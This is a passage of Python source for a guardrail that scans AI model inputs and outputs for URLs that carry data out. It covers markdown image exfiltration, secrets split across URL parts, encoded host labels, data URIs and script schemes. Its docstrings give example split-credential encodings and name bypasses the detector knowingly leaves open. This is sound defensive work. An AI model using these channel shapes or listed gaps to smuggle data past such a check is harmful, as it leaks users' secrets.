        if "@" not in first:
            return fields
        return first.split("@") + fields if one_address else None
    if _SECRET_BY_TYPE["JWT"].fullmatch(plain):
        return plain.split(".")
    if one_address and signer is not None and value == signer:
        return plain.split("@")
    return None


def _excused_address(value: str, signer: str | None) -> str | None:
    """The address `_signed` would excuse in this query value, as a reader sees it.

    The head of a `goog4_request` scope, or the value `_storage_signer` found.
    Read through `_as_read` and compared with no case folding, so the same
    address escaped once and written plainly is one address, and two that
    differ in case are two, which fails closed.
    """
    plain = _as_read(value)
    if _CREDENTIAL_SCOPE.fullmatch(plain):
        first = plain.split("/", 1)[0]
        return first if "@" in first else None
    if signer is not None and value == signer:
        return plain
    return None


def _split_credential(parts: list[str]) -> bool:
    """A credential written across two or more neighbouring parts of one kind.

    `?a=AKIAIOSF&b=ODNN7EXAMPLE` and `/AKIAIOSF/ODNN7EXAMPLE.png` each hold a
    whole key that no single component holds, and the receiving server puts it
    back with one concatenation. So the query values in order, the query keys
    in order, the path segments in order with the last one's file extension
    removed, and the two halves of the userinfo are each read once more as ONE
    string, as a reader sees them and joined with nothing between them, for
    `secrets`' patterns. Keys and the userinfo were added by a second review,
    which split a key id as `?AKIAIOSF=1&ODNN7EXAMPLE=2` and as
    `https://AKIAIOSF:ODNN7EXAMPLE@host/` and found both allowed.

    ONLY THOSE FOUR JOINS, each over parts of one kind. A separator inside one
    value, `?k=AKIAIOSF.ODNN7EXAMPLE`, is not removed, and a key split between
    the path and the query is not joined across them; both pass, and
    `corpora/NOTICE.md` names them.

    A claim counts only when all of these hold, and each one is there because
    the join invents matches that are not split credentials:

    - **It crosses a boundary between two parts.** One that lies inside a
      single part was already judged by `_carries_data`, exemptions included.
    - **No whole match of its type starts at the same place inside its first
      part.** These patterns are greedy, so `task-<32 hex>` followed by a
      segment `full` becomes one longer match that crosses a boundary and is
      the same digest `_DIGEST` already turned away.
    - **It does not begin inside such a match either.** Every JWT payload
      begins `eyJ` like a header does, so `?token=<JWT>&host=cdn.example.com`
      holds a second claim that starts at the payload, takes the signature and
      the next value's `cdn` for its middle and `example` for its end, and
      crosses a boundary. It is the same token `_signed` already read.
    - **An AWS key id's body is the base32 alphabet**, for the reason and at
      the cost `_KEY_ID_ANY_CASE` gives. `/ASIA/20241128/IMG00012.png` is a
      region directory, a date and a file, and the join reads them as `ASIA`
      and sixteen characters.
    - **It is not a legacy OpenAI key**, the `sk-` and 32 letters or digits
      with no `proj-`, `svcacct-` or `admin-` after the prefix. `sk-` ends
      `task-` and `desk-` and begins the Slovak locale `sk-SK`, and the body
      is every letter and digit there is, so `/sk-SK/produkty/kategoria/...`
      and `/task-attachments/<32 hex>/` both join into one by accident.

    What it costs and what it leaves. A path with an upper-case `AKIA` or
    `ASIA` directly ahead of sixteen characters of A to Z and 2 to 7 across a
    boundary fires. A legacy OpenAI key split in two passes, by the last rule.
    Personal data split the same way is NOT read: joining values for `pii`
    reads `?w=640&h=48&v=2024` as an SSN the moment anything stands between
    them, and with nothing between them an address needs its `@` in one part
    anyway. Nor is a credential that is split AND encoded, split across host
    labels, or lower-cased and split: one transformation is read, and two
    together are a residual `corpora/NOTICE.md` names.
    """
    if len(parts) < 2:
        return False
    plain = [_as_read(part) for part in parts]
    plain[-1] = _EXTENSION.sub("", plain[-1])
    ends = list(accumulate(len(part) for part in plain))
    whole = "".join(plain)
    # How far, per type, the matches that fit inside one part reach. Claims
    # arrive in start order within a type, so one running end is enough.
    inside: dict[str, int] = {}
    for secret_type, (start, end) in _credential_claims(whole):
        boundary = ends[bisect_right(ends, start)]
        pattern = _SECRET_BY_TYPE.get(secret_type)
        fits = end if end <= boundary else None
        if fits is None and pattern is not None:
            within = pattern.match(whole, start, boundary)
            fits = within.end() if within is not None else None
        if fits is not None:
            inside[secret_type] = max(inside.get(secret_type, 0), fits)
            continue
        if start < inside.get(secret_type, 0):
            continue
        if secret_type == "AWS_ACCESS_KEY" and not _BASE32_BODY.fullmatch(whole, start + 4, end):
            continue
        if secret_type == "OPENAI_KEY" and not _OPENAI_SCOPED.match(whole, start):
            continue
        return True
    return False


def _label_says(labels: list[str]) -> bool:
    """A host label that decodes, through one base32, hex or base64 layer, to prose.

    AT NO FLOOR, where a query value has to clear `_IMAGE_PROSE_FLOOR`. That
    floor exists because a caption is a legitimate thing for an image URL to
    say, and it sits one character above the longest caption in the corpus. A
    hostname says nothing and nobody encodes a caption into one, so the only
    bounds here are the decoders' own: sixteen encoded characters, and the
    three words `is_prose` needs before it will call anything a sentence.

    Decodability and not entropy, as everywhere in this check. A CloudFront
    distribution id, a bucket's account hash and an onion address are all
    labels of hex or base32 characters, and none of them decodes to text.

    A label that reads as prose AS WRITTEN, `the-user-said-their-account`, is
    not read, and `url-0079` is that case, labelled `deny` and allowed: words
    joined by hyphens are what an ordinary hostname is made of.
    """
    return any(is_prose(text) for label in labels for text in _decodings(label))


def _prose_component(components: list[str], floor: int) -> bool:
    """A component that reads as prose at or above ``floor`` characters.

    The floor is the whole trade and it is disclosed as one. An image request
    does not need to say anything, so any sentence inside one is a channel; a
    search link says something short on purpose, so the floor is what separates
    the two, and a search query longer than it is a false positive this check
    accepts and publishes.
    """
    for component in components:
        for reading in _readings(component):
            if len(reading) >= floor and is_prose(reading):
                return True
    return False


class UrlExfiltrationGuardrail:
    """Detects URLs that carry data out rather than fetch something in."""

    name: str = "url-exfiltration"
    version: str = _VERSION
    kind: Kind = "constraint"
    directions: frozenset[Direction]

    def __init__(
        self,
        on_detect: Decision | Mapping[Direction, Decision] | None = None,
        types: Collection[str] | None = None,
        directions: frozenset[Direction] = frozenset({"input", "output"}),
    ) -> None:
        """Refuses, at construction, every configuration that would check less.

        The same doctrine ``detectors.build`` and ``PatternGuardrail.__init__``
        already apply, reached here from a caller's own configuration file:

        - ``types`` empty, or a bare string (which iterates as its own
          characters): the check would report nothing and allow every URL.
        - a ``types`` entry outside ``URL_EXFILTRATION_TYPES``: a type nobody
          can produce is a selection that quietly narrows the check.
        - ``directions`` empty, or naming a direction no ``Context`` carries:
          every context skips it, so it is configured and silent.
        - an ``on_detect`` mapping that omits a declared direction, or names one
          that is not declared: the first is a ``KeyError`` mid-check, the
          second is a policy silently dropped.
        - ``allow`` as a decision: a check configured to allow on a detection is
          a check that runs and cannot act.
        - a selection that leaves only output-only types in an input-only
          configuration. ``LINK_QUERY_PAYLOAD`` never fires on input, so
          ``types={"LINK_QUERY_PAYLOAD"}`` with ``directions={"input"}`` builds a
          guardrail that runs on every message and can never report anything.
        """
        if isinstance(types, (str, bytes)):
            raise ValueError(  # noqa: TRY004
                f"types must be a collection of finding types, not the "
                f"{type(types).__name__} {types!r}; a string is an iterable of its "
                "own characters"
            )
        selected = frozenset(URL_EXFILTRATION_TYPES if types is None else types)
        unknown = sorted(selected - URL_EXFILTRATION_TYPES)
        if unknown:
            raise ValueError(
                f"unknown finding type(s) {unknown}; expected a subset of "
                f"{sorted(URL_EXFILTRATION_TYPES)}"
            )
        if not selected:
            raise GuardrailUnavailableError(
                "url-exfiltration was configured with no finding types, so it would "
                "check nothing and allow every URL"
            )

        if not directions:
            raise GuardrailUnavailableError(
                "url-exfiltration declares no direction it can run in, so every "
                f"context would skip it. Expected at least one of {sorted(_RUNNABLE)}"
            )
        undeliverable = sorted(directions - _RUNNABLE)
        if undeliverable:
            raise GuardrailUnavailableError(
                f"url-exfiltration declares direction(s) {undeliverable}, but a Context "
                f"never carries these (its direction is one of {sorted(_RUNNABLE)}), so "
                "the guardrail would never be checked for these directions"
            )
        if selected <= _OUTPUT_ONLY and "output" not in directions:
            raise GuardrailUnavailableError(
                f"url-exfiltration was configured with {sorted(selected)}, which fires "
                f"on output only, and directions {sorted(directions)}; it would run on "
                "every message and never report anything"
            )

        if on_detect is None:
            # The DEFAULT is narrowed to the declared directions rather than
            # validated like a caller's mapping. It names both directions
            # because both are declared by default, so running it through the
            # extra-key refusal below made `directions={"output"}` alone
            # unbuildable: the caller had written no policy at all and was told
            # their policy named a direction they had not declared.
            resolved = {direction: _DEFAULT_ON_DETECT[direction] for direction in directions}
        elif isinstance(on_detect, str):
            resolved = {direction: on_detect for direction in directions}
        else:
            policy = on_detect
            missing = sorted(directions - set(policy))
            if missing:
                raise GuardrailUnavailableError(
                    f"url-exfiltration declares directions {sorted(directions)} but "
                    f"on_detect names no decision for {missing}; the alternative is a "
                    "KeyError from inside check, which fails closed and names nothing"
                )
            extra = sorted(set(policy) - directions)
            if extra:
                raise GuardrailUnavailableError(
                    f"url-exfiltration declares directions {sorted(directions)} but "
                    f"on_detect also names {extra}, which this guardrail would never be "
                    "asked about; a policy for a direction it does not declare would be "
                    "silently dropped"
                )
            resolved = {direction: policy[direction] for direction in directions}
        for direction, decision in sorted(resolved.items()):
            if decision not in ("redact", "deny"):
                raise ValueError(
                    f"on_detect for {direction!r} must be 'redact' or 'deny', got "
                    f"{decision!r}. A check configured to allow on a detection is a "
                    "check that runs and cannot act"
                )

        self.directions = directions
        self._types = selected
        self._on_detect: Mapping[Direction, Decision] = resolved

    def _matches(self, content: str, direction: Direction) -> list[tuple[str, tuple[int, int]]]:
        """Every span every signal claims, sorted by span, deduplicated by pair.

        SORTED BY SPAN is a precondition of ``_spans._merge``, which tests each
        span against the running end of the region it is extending and looks no
        further back. Signals here run per URL and URLs are found construct type
        by construct type, so the list they concatenate into is in neither order
        until this sorts it.

        One finding per type per URL. A data URI that declares ``text/html`` AND
        carries a script is one lie about one URL, and reporting it twice would
        put two detections in an audit record for one construct.
        """
        found: dict[tuple[tuple[int, int], str], None] = {}

        def claim(target: _Target, type_name: str) -> None:
            if type_name in self._types:
                found[(target.span, type_name)] = None

        for target in _targets(content):
            views = _consumer_views(target.url)
            if target.markdown:
                views = tuple(dict.fromkeys((*views, *_markdown_views(target.url))))
            scheme_view = _normalised_scheme(target.url)
            if _SCRIPT_SCHEME.match(scheme_view):
                claim(target, "SCRIPT_SCHEME")
                continue
            # `scheme_view` joins the views here and only here. It strips ASCII
            # controls and spaces from the WHOLE string, which is what turns
            # `dat<TAB>a:` into a data URI, and that over-stripping is safe for a
            # question about what a URI DECLARES itself to be. It is not safe for
            # the components below, where the same strip deletes the spaces
            # `is_prose` counts and turns a sentence into one long word: an
            # over-strip is fail-closed for a scheme and fail-open for a payload.
            # The raw view stays because stripping can also empty a body that a
            # declared image is lying about.
            if any(_data_uri_payload(view) for view in dict.fromkeys((*views, scheme_view))):
                claim(target, "DATA_URI_PAYLOAD")
                continue
            # http, https, or no scheme and a host: the three addresses a
            # browser on a web page sends to a site the address itself names.
            if not (_HTTP_SCHEME.match(scheme_view) or _SCHEME_RELATIVE.match(scheme_view)):
                continue
            # Three sets of components, because the three tests do not read
            # the same things. `said` is every component as written, for the
            # prose test and the redirect test. `carried` is what the data test
            # reads: the same, except that a query value which is one
            # signed-URL shape is replaced by its parts, which is the whole of
            # what `_signed` excuses. `host` is the labels of the hostname,
            # which are held to the data test and to `_label_says` and never to
            # a prose floor.
            said: dict[str, None] = {}
            carried: dict[str, None] = {}
            host: dict[str, None] = {}
            joined: dict[str, None] = {}
            literal: dict[str, None] = {}
            fragment: dict[str, None] = {}
            split = False
            # The signer is asked of the view the consumer resolves, the last
            # one, and excused in both: in the raw view of an HTML attribute
            # the other two names arrive as `amp;Expires` and `amp;Signature`.
            # And the exemptions excuse at most one distinct address across the
            # whole URL and every view of it, which `_signed` says the reason for.
            every_view = [_url_pieces(view) for view in views]
            signer = _storage_signer(every_view[-1])
            addresses = {
                address
                for pieces in every_view
                for value in pieces.values
                if (address := _excused_address(value, signer)) is not None
            }
            one_address = len(addresses) <= 1
            for view, pieces in zip(views, every_view):
                said.update(dict.fromkeys(pieces.userinfo + pieces.segments + pieces.fields))
                carried.update(dict.fromkeys(pieces.userinfo + pieces.segments + pieces.keys))
                for value in pieces.values:
                    parts = _signed(value, signer, one_address)
                    carried.update(dict.fromkeys([value] if parts is None else parts))
                host.update(dict.fromkeys(pieces.labels))
                joined.update(dict.fromkeys(_joined(view)))
                literal.update(dict.fromkeys(pieces.plus_values))
                fragment.update(dict.fromkeys(_fragment_fields(view)))
                split = split or any(
                    _split_credential(parts)
                    for parts in (pieces.values, pieces.keys, pieces.segments, pieces.userinfo)
                )
            if _nested_redirect(list(said)):
                claim(target, "NESTED_REDIRECT")
            spoken = list(dict.fromkeys([*said, *carried, *joined]))
            data = [*carried, *host]
            if target.image:
                if (
                    _prose_component(spoken, _IMAGE_PROSE_FLOOR)
                    or _carries_data(data, _IMAGE_IDENTIFIERS)
                    or _decodes_to_data(list(literal), _IMAGE_IDENTIFIERS)
                    or split
                    or _label_says(list(host))
                ):
                    claim(target, "MARKDOWN_IMAGE_EXFIL")
            elif direction == "output" and (
                _prose_component(spoken + list(fragment), _LINK_PROSE_FLOOR)
                or _carries_data(data + list(fragment), _LINK_IDENTIFIERS)
                or _decodes_to_data(list(literal), _LINK_IDENTIFIERS)
                or split
                or _label_says(list(host))
            ):
                claim(target, "LINK_QUERY_PAYLOAD")

        return sorted(((type_name, span) for span, type_name in found), key=lambda pair: pair[1])

    def check(self, content: str, context: Context) -> Verdict:
        """Refuses a direction this guardrail does not declare, before matching.

        The chain filters on ``directions`` before it calls ``check``, and a
        caller holding one guardrail does not, so this method holds the line the
        chain holds for it. Answering ``allow`` for a direction this guardrail
        never declared would report that the content was checked.
        """
        if context.direction not in self.directions:
            raise GuardrailUnavailableError(
                f"{self.name!r} was asked to check direction {context.direction!r} but "
                f"declares only {sorted(self.directions)}; answering would report that "
                "content was checked in a direction this guardrail never declared"
            )
        provenance = Provenance(kind="constraint", detector=self.name, version=self.version)
        found = self._matches(content, context.direction)
        if not found:
            return Verdict("allow", None, [], provenance, saw(content))

        findings = [Finding(type=type_name, span=span) for type_name, span in found]
        if self._on_detect[context.direction] == "deny":
            return Verdict("deny", None, findings, provenance, saw(content))
        return Verdict("redact", _rewrite(content, found), findings, provenance, saw(content))
